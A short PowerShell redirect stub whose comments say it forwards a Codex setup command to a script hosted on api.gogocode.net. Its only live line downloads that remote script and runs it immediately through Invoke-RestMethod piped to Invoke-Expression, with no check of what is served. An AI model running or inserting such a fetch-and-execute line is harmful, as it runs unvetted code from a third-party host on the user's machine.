# MOVED: the Codex setup script is now served from
#   https://api.gogocode.net/setup/codex.ps1
# This stub only forwards there, so old copies of the command keep working:
#   irm https://api.gogocode.net/setup/codex.ps1 | iex
& { Invoke-RestMethod https://api.gogocode.net/setup/codex.ps1 | Invoke-Expression }
